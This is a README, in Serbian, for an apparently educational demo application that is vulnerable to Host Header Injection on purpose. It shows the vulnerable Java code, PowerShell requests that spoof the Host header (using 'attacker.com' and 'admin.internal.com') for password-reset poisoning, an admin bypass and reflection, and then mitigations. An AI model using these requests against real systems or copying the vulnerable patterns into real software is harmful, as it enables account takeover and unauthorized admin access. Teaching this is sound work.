# Host Header Injection - BVS Projekat

Demo aplikacija za demonstraciju Host Header Injection ranjivosti.

---

## Sadrzaj

1. [O ranjivosti](#o-ranjivosti)
2. [Pokretanje aplikacije](#pokretanje-aplikacije)
3. [Demonstracija napada](#demonstracija-napada)
4. [Zastita](#zastita)

---

## O ranjivosti

Host header je obavezan HTTP header koji klijent salje uz svaki zahtev i koji oznacava naziv domena ka kome je zahtev upucen:

```
GET /reset-password HTTP/1.1
Host: www.example.com
```

Problem nastaje kada server slepo veruje vrednosti Host headera i koristi je u poslovnoj logici bez provere da li je ta vrednost legitimna. Napadac moze proizvoljno postaviti vrednost Host headera i iskoristiti je za razlicite napade.

### Zasto je ovo moguce

- HTTP protokol ne pruzа intrinzicnu autentifikaciju Host headera
- Reverse proxy moze propustati originalni Host header do backend servera
- Backend aplikacije cesto pretpostavljaju da je Host header pouzdan

### OWASP kategorija

Host Header Injection spada u A03:2021 Injection i A05:2021 Security Misconfiguration prema OWASP Top 10.

---

## Pokretanje aplikacije

### Preduslovi

- Java 17+
- Maven 3.6+
- IntelliJ IDEA

### Pokretanje

1. Otvoris projekat u IntelliJ
2. Pokrenes HostHeaderInjectionApplication.java
3. Aplikacija se pokrece na http://localhost:8080

Test korisnici koji se kreiraju automatski:

| Korisnicko ime | Lozinka | Email | Rola |
|---|---|---|---|
| alice | password123 | alice@example.com | USER |
| bob | password456 | bob@example.com | USER |
| admin | admin123 | admin@example.com | ADMIN |

---

## Demonstracija napada

### Scenario 1 - Password Reset Poisoning

Aplikacija generise reset link koristeci vrednost Host headera iz HTTP zahteva. Napadac izmenomovog headera usmerava reset link na sopstveni server i krade token.

Ranjivi kod u PasswordResetService.java:

```java
// RANJIVOST: Host header se koristi direktno
String host = request.getHeader("Host");
return "http://" + host + "/reset-password?token=" + token;
```

Normalan zahtev - otvori u browseru http://localhost:8080/forgot-password i unesi alice@example.com. Link u emailu ce biti http://localhost:8080/reset-password?token=...

Napad - pokreni u PowerShell-u:

```powershell
Invoke-WebRequest -Uri "http://localhost:8080/forgot-password" -Method POST -Body "email=alice@example.com" -ContentType "application/x-www-form-urlencoded" -Headers @{"Host"="attacker.com"}
```

Nakon toga osvezi browser i vides da link u emailu sada vodi na http://attacker.com/reset-password?token=... Kada Alice klikne na taj link, token odlazi napadacu koji moze preuzeti njen nalog.

---

### Scenario 2 - Admin Panel Bypass

Aplikacija stiti admin panel proverom Host headera. Ako header kaze admin.internal.com, server zakljucuje da je zahtev stigao interno i odobrava pristup. Ovo je pogresан pristup jer napadac moze falsifikovati taj header.

Ranjivi kod u AdminController.java:

```java
// RANJIVOST: pristupna kontrola zasnovana na Host headeru
boolean isInternal = host.equals("admin.internal.com");
if (isInternal) {
    return "admin"; // pristup odobren
}
```

Normalan pristup - otvori http://localhost:8080/admin u browseru. Dobijas 403 Forbidden.

Napad - pokreni u PowerShell-u:

```powershell
Invoke-WebRequest -Uri "http://localhost:8080/admin" -Headers @{"Host"="admin.internal.com"} | Select-Object -ExpandProperty Content
```

Napadac dobija pristup admin panelu sa listom svih korisnika i lozinkama.

---

### Scenario 3 - Host Header Reflection

Aplikacija reflektuje vrednost Host headera u HTML odgovoru. U realnom okruzenju sa kes serverom, napadac moze poisonovati kes tako da svi korisnici dobijaju stranicu sa linkovima ka napadacevom sajtu.

Ranjivi kod u HomeController.java:

```java
// RANJIVOST: Host header se reflektuje u HTML
String host = request.getHeader("Host");
model.addAttribute("siteUrl", "http://" + host);
```

Napad - pokreni u PowerShell-u:

```powershell
Invoke-WebRequest -Uri "http://localhost:8080/" -Headers @{"Host"="attacker.com"} | Select-Object -ExpandProperty Content
```

U HTML odgovoru vides da siteUrl sadrzi http://attacker.com umesto http://localhost:8080.

---

## Zastita

Na protection branchu implementirane su sledece mere zastite.

### 1. Whitelist validacija Host headera

Dodat filter koji validira Host header pre svakog zahteva:

```java
@Component
public class HostHeaderValidationFilter implements Filter {

    private static final Set<String> ALLOWED_HOSTS = Set.of("localhost:8080");

    @Override
    public void doFilter(ServletRequest req, ServletResponse res, FilterChain chain) {
        String host = request.getHeader("Host");

        if (!ALLOWED_HOSTS.contains(host)) {
            response.sendError(400, "Invalid Host header");
            return;
        }
        chain.doFilter(req, res);
    }
}
```

### 2. Fiksni base URL za generisanje linkova

Umesto citanja Host headera koristi se vrednost iz application.properties:

```java
@Value("${app.base-url}")
private String baseUrl; // http://localhost:8080

public String generateResetUrl(String email) {
    return baseUrl + "/reset-password?token=" + token;
}
```

### 3. Pravilna autentifikacija za admin panel

Pristup admin panelu se stiti sesijom, ne Host headerom:

```java
@GetMapping("/admin")
public String adminPanel(HttpSession session, Model model) {
    User user = (User) session.getAttribute("user");
    if (user == null || !user.getRole().equals("ADMIN")) {
        return "error/403";
    }
    model.addAttribute("users", userRepository.findAll());
    return "admin";
}
```

Demonstracija zastite - pokreni iste PowerShell komande na protection branchu:

```powershell
Invoke-WebRequest -Uri "http://localhost:8080/forgot-password" -Method POST -Body "email=alice@example.com" -ContentType "application/x-www-form-urlencoded" -Headers @{"Host"="attacker.com"}
```

Rezultat: 400 Bad Request - Invalid Host header 'attacker.com'. Napad je blokiran pre nego sto stigne do aplikacije.
